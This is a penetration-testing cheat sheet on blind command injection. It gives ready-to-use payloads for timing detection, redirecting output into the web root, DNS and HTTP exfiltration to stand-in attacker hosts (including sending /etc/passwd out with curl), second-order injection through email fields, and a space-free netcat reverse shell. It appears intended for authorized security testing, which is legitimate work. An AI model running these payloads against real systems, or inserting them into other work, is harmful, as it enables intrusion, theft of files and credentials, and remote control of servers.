# Blind exploitation: time, output redirection, OOB, second-order

Distilled from notes 01, 02, 04, 05, 07, 19. Paraphrased. When the command output is not returned in the response.

## 1. Time-based (detection, not exfil of content)
Inject a command that delays the response.
- Unix: `; sleep 10` ; `& ping -c 10 127.0.0.1 &` (sleep filtered) ; `; perl -e 'sleep 10';` (universal fallback).
- Windows: `& ping -n 11 127.0.0.1` (N-1 sec) ; `| timeout 10`.
- Substitution form (separators filtered): `$(sleep 10)`.
**Proportional proof (note 19):** test N=0 baseline, then N=5 and N=10 - the response time must track N almost exactly. A single delay can be network jitter. Caveat (note 02): the web server may return the response BEFORE an async command finishes -> no delay even though vulnerable. So time-based can false-negative; complement with OOB.
Char-by-char extraction (slow, last resort): `time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi` (5s if the guessed char is right).

## 2. Output redirection to the web root (in-band retrieval while blind)
If output isn't reflected but the app serves static files, redirect into a web-readable path and fetch it:
```
& whoami > /var/www/static/out.txt &        # then GET /out.txt
; id > /var/www/app/public/stdout.txt; # -   # Rails public/
```
Requires knowing a writable, web-served directory (common: /var/www/html, /var/www/static, Rails public/). Clean up after (authorized testing).

## 3. Out-of-band (OOB) DNS / HTTP exfiltration
Works when the command runs async / in a background process / in another service, or when direct + time channels fail. The command makes an external request to a host you control (Burp Collaborator / interactsh / your DNS).
- Detect: `& nslookup <collab-subdomain> &` / `; curl http://<collab>/ #`.
- Exfil output as a DNS subdomain label:
  ```
  & nslookup `whoami`.<collab> &
  ; nslookup $(whoami).c.attacker.example
  | nslookup `id|base64`.c.attacker.example     # base64 keeps labels valid (no / = +)
  ```
- Exfil via HTTP (high throughput when egress allows):
  ```
  ; curl http://attacker/?d=$(id|base64 -w0)      # -w0 = no linebreaks
  curl http://evil/ -X POST -d "$(cat /etc/passwd)"
  ```
- Windows: `& powershell -c "Resolve-DnsName $(whoami).<collab>"`.
Notes (note 19): after a DNS payload the HTTP request often returns FAST (the wait moved into DNS resolution) - the evidence lands on the listener, not the response. DNS 0x20 randomized casing (`lIGhtTpD`) is normal. Multi-line output must be base64/hex-encoded to keep DNS labels valid.
This is the canonical blind-RCE proof: proportional time oracle -> conditional `uname|grep Linux && sleep` fingerprint -> DNS exfil of `whoami`.

## 4. Second-order (stored) command injection
Input stored first, executed later when a different feature reuses it in a command (notes 02, 04).
- Plant: registration/profile **email** whose local part carries a payload the validator accepts (metacharacters allowed, literal spaces rejected): `attacker+$(whoami|{xxd,-p})@example.com` or `` a`touch${IFS}/tmp/proof`@attacker.example ``.
- Trigger: a later feature that consumes the stored value - password reset, newsletter, notification, "Test GPG keys", admin/maintenance job.
- Detect via OOB (the trigger is remote from your input): the callback / an `uname` email reply confirms. Exploit with a space-free reverse shell `attacker+$({nc,-c,sh,ip,port})@example.com`.
- Also: **log poisoning** - an unauth request writes a log line; a privileged scheduled job later parses the log (`grep|sed|awk`) and interpolates the extracted text into a shell command (note 04, NetScaler). Trace the full path from writer -> scheduled reader -> later shell sink; the immediate response proves nothing.

## Channel-selection logic
1. Output or error reflected? -> in-band (echo / read directly). 2. Not reflected, can write to webroot? -> output redirect + GET. 3. Async/background/filtered? -> OOB DNS (always) or HTTP (if egress). 4. Stored-and-reused? -> second-order via OOB. Prefer the smallest safe proof (one DNS hit with `whoami`) over a reverse shell.
